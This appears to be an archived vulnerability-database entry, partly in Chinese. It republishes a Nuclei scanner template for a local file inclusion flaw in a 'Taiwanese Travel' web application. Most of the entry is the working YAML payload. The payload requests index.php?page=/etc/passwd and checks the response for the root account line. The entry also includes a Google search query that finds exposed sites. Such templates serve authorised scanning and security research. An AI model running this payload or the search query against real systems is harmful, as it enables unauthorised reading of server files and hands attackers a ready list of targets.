---
title: 'taiwanese-travel-lfi: Taiwanese Travel - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Taiwanese Travel
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/taiwanese-travel-lfi.yaml
biupoc_url: https://poc.biu.life/ti/Sj5h_Dv-xgNwfGynLk6cHi7KsU_t5MJjHpBmlPEJlrV4AkUPmT0-jfXkzP33IYzhQJuzQL-RKkCf49h7PolZJUXo0YxRPDLwS2vF
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://www.scribd.com/document/750003702/nykaa
---

# taiwanese-travel-lfi: Taiwanese Travel - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Sj5h_Dv-xgNwfGynLk6cHi7KsU_t5MJjHpBmlPEJlrV4AkUPmT0-jfXkzP33IYzhQJuzQL-RKkCf49h7PolZJUXo0YxRPDLwS2vF) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Taiwanese Travel
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The vulnerability in '/index.php?page=' allows for Local File Inclusion (LFI), granting attackers the ability to include and potentially execute files on the server, compromising the application's security

## PoC

```yaml
id: taiwanese-travel-lfi

info:
  name: Taiwanese Travel - Local File Inclusion
  author: r3Y3r53
  severity: high
  description: |
    The vulnerability in '/index.php?page=' allows for Local File Inclusion (LFI), granting attackers the ability to include and potentially execute files on the server, compromising the application's security
  reference:
    - https://www.exploitalert.com/view-details.html?id=35607
  metadata:
    verified: true
    max-request: 1
    google-query: intext:"COPYRIGHT" inurl:?page=regulation.php
  tags: lfi,unauth,taiwanese,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/index.php?page=/etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:x:0:0:"

      - type: word
        part: body
        words:
          - "travel"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100c4da301b66a883ec3cbd909fc56cbaaec4058127a0f272b5369fca8e67d57d6a0221009da7fcef2c37b07d41057b9a1b32aec3a0324d40d2d0e31ac8f42f1d8765de5a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_taiwanese-travel-lfi-taiwanese-travel-local-file-inclusion.yaml`](../../pocs/2025/2025_taiwanese-travel-lfi-taiwanese-travel-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/taiwanese-travel-lfi.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://www.scribd.com/document/750003702/nykaa
